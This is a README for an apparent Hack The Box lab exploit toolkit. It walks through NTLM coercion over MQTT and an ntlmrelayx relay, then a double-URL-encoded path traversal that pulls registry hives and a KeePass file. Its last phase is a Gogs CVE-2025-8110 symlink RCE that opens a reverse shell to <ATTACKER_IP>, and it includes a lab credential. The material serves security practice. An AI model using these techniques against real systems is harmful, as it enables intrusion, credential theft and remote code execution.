# Ghostlink Exploit Toolkit

Scripts for the **Hack The Box - Ghostlink** machine (Windows, Active Directory, Hard).

Full writeup: [Ghostlink](https://asbawy.com/writeups/htb-ghostlink)

---

## The Scripts

| File                                               |  Language  | Primary Function & Attack Vector                                                                                                                                                              |
| :------------------------------------------------- | :--------: | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **[`mqtt_trigger.py`](./mqtt_trigger.py)**         | `Python 3` | Publishes a modified telemetry JSON payload over MQTT (`1883/tcp`) to coerce NTLM authentication from `svc_canary`.                                                                           |
| **[`relay_bridge.py`](./relay_bridge.py)**         | `Python 3` | Custom Impacket `ntlmrelayx` HTTP attack plugin that serializes relayed requests through a local HTTP proxy (`127.0.0.1:18080`) to eliminate SOCKS socket desync.                             |
| **[`traversal_fetch.py`](./traversal_fetch.py)**   | `Python 3` | Abuses double URL-encoded path traversal (`%252e%252e%255c`) on the secureshare `/api/download` endpoint to extract arbitrary files as `svc_canary`.                                          |
| **[`hive_inspect.py`](./hive_inspect.py)**         | `Python 3` | Parses the exfiltrated `ntuser.dat` registry hive to extract `RecentDocs`, `ComDlg32`, and `TypedPaths` history for artifact discovery.                                                       |
| **[`gogs_symlink_rce.py`](./gogs_symlink_rce.py)** | `Python 3` | End-to-end exploit for **CVE-2025-8110** on Gogs 0.13.3. Uses `vroth` credentials to create a repo, commit a `.git/config` symlink, overwrite `core.sshCommand`, and trigger a reverse shell. |
| **[`cve2025_8110_ref.py`](./cve2025_8110_ref.py)** | `Python 3` | Standalone reference exploit by zAbuQasem for Gogs CVE-2025-8110 featuring automatic user registration, CSRF extraction, and proxying support.                                                |

---

## The Attack, Step by Step

### Phase 1: MQTT Discovery & Coercion

Set `BROKER` at the top of `mqtt_trigger.py` to your target, and start the relay from phase 2 first. The address is yours, where the relay listens:

```bash
python3 mqtt_trigger.py http://<ATTACKER_IP>/
```

### Phase 2: NTLM Relay Bridge (Zero Socket Desync)

Copy `relay_bridge.py` into the `impacket/examples/ntlmrelayx/attacks/` folder of your Impacket installation, then run the relay without `-socks`. It opens a proxy on `127.0.0.1:18080`:

```bash
ntlmrelayx.py -t http://gpz-op26-secure.ghostlink.htb --http-port 8888 \
    --no-smb-server --no-rdp-server --no-mssql-server --no-rpc-server \
    --keep-relaying
```

### Phase 3: Double URL-Encoded Traversal File Fetcher

```bash
# Download win.ini to test traversal
python3 traversal_fetch.py '..\..\..\..\..\..\..\windows\win.ini'

# Exfiltrate user registry hive
python3 traversal_fetch.py '..\..\..\..\..\..\..\Users\svc_canary\ntuser.dat' loot/ntuser.dat

# Download KeePass bundle
python3 traversal_fetch.py '..\..\Documents\Operations\Management\db.zip' loot/db.zip
```

### Phase 4: Registry Forensics

```bash
python3 hive_inspect.py loot/ntuser.dat
```

### Phase 5: Gogs Symlink RCE (CVE-2025-8110)

```bash
python3 gogs_symlink_rce.py \
    -u http://gpz-op26-toolkits.ghostlink.htb \
    -U vroth \
    -P 'mOo03jpsqx8JQYMBwvFP' \
    -H <ATTACKER_IP> \
    -p 9002
```

---

## What to Install

```bash
pip3 install paho-mqtt impacket python-registry requests beautifulsoup4 rich pykeepass
```
